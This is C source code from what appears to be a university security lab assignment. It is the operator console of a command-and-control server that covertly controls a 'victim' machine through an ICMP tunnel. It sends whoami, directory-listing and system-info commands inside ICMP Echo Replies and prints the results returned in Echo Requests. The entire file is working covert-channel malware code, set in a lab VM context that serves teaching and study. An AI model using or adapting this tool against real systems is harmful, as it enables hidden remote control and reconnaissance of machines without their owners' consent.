/* BSIT. Лабораторная работа 3. Вариант 2 - ICMP-туннель.
 * Управляющая программа C2-сервера (ВМ №2).
 *
 * Принимает результаты команд из ICMP Echo Request от жертвы,
 * отправляет команды в ICMP Echo Reply. Даёт оператору консоль:
 *   whoami            - узнать имя пользователя на жертве
 *   dir [путь]        - листинг каталога на жертве
 *   sysinfo           - информация о системе жертвы
 *   exit              - завершить сеанс (передать BYE)
 *
 * Запуск (от администратора - для raw-сокета):
 *   tunnel_c2.exe <IP жертвы> [id сессии]
 */
#include "common.h"

int main(int argc, char **argv)
{
    const char *victim_str;
    uint32_t victim_ip;
    uint16_t session;
    SOCK_T s;
    tun_ep ep;
    char resp[TUN_MSG_MAX + 1];
    int want_bye = 0;

    if (argc < 2) {
        fprintf(stderr,
                "Использование: %s <IP жертвы (ВМ №1)> [id сессии]\n"
                "Пример: %s 192.168.56.10 1\n",
                argv[0], argv[0]);
        return 1;
    }
    victim_str = argv[1];
    session = (uint16_t)(argc > 2 ? atoi(argv[2]) : 1);
    if (session == 0)
        session = 1;

    victim_ip = ip_from_string(victim_str);
    if (!victim_ip) {
        fprintf(stderr, "Неверный IP-адрес: %s\n", victim_str);
        return 1;
    }

    if (sock_init() != 0) {
        fprintf(stderr, "Не удалось инициализировать Winsock\n");
        return 1;
    }

    s = raw_icmp_socket();
    if (s == SOCK_INVALID) {
        fprintf(stderr,
                "Не удалось создать raw-socket (ошибка %d).\n"
                "Запустите программу от имени администратора.\n",
                LAST_ERR);
        return 1;
    }

    ep_init(&ep, s, victim_ip, session, 0);

    printf("ICMP-туннель: C2-сервер. Жертва = %s, сессия %u\n",
           victim_str, session);
    printf("Команды: whoami | dir [путь] | sysinfo | exit\n");

    for (;;) {
        char cmd[64] = { 0 };
        char arg[TUN_MSG_MAX] = { 0 };

        printf("C2> ");
        fflush(stdout);
        if (!fgets(cmd, sizeof cmd, stdin))
            break;
        cmd[strcspn(cmd, "\r\n")] = 0;
        if (!cmd[0])
            continue;
        {
            char *sp = strchr(cmd, ' ');
            if (sp) {
                *sp = 0;
                strncpy(arg, sp + 1, sizeof arg - 1);
            }
        }

        if (strcmp(cmd, "exit") == 0) {
            want_bye = 1;
        } else if (strcmp(cmd, "whoami") == 0 ||
                   strcmp(cmd, "sysinfo") == 0) {
            arg[0] = 0;
        } else if (strcmp(cmd, "dir") != 0) {
            printf("Неизвестная команда. Доступно: whoami, dir, sysinfo, exit\n");
            continue;
        }

        /* команда -> жертве (в Echo Reply) */
        {
            char wire[TUN_MSG_MAX];
            int wlen = snprintf(wire, sizeof wire, "%s%s%s",
                                cmd, arg[0] ? " " : "", arg);
            if (ep_send_msg(&ep, wire, wlen) != 0) {
                printf("Жертва не отвечает (нет ACK за 5 попыток).\n");
                continue;
            }
        }

        if (want_bye) {
            uint8_t bye[TUN_HDR_LEN];
            tun_pack(bye, TUN_TYPE_BYE, ep.tx_dir, ep.session, 0, 0);
            icmp_send_echo(s, victim_ip, ep.my_type, ep.icmp_id, 0x2222,
                           bye, TUN_HDR_LEN);
            printf("Сеанс завершён.\n");
            break;
        }

        /* результат <- от жертвы (в Echo Request).
         * Таймаут с запасом: большой dir - сотни чанков в режиме
         * stop-and-wait, каждая потеря ACK стоит 1 с ретрансмиссии. */
        {
            int n = ep_recv_msg(&ep, resp, TUN_MSG_MAX, 60000);
            if (n == -2) {
                printf("Жертва закрыла сеанс.\n");
                break;
            }
            if (n <= 0) {
                printf("Таймаут: результат не получен.\n");
                continue;
            }
            resp[n] = 0;
            printf("--- результат от жертвы ---\n%s\n---------------------------\n",
                   resp);
        }
    }

    sock_close(s);
    sock_done();
    return 0;
}
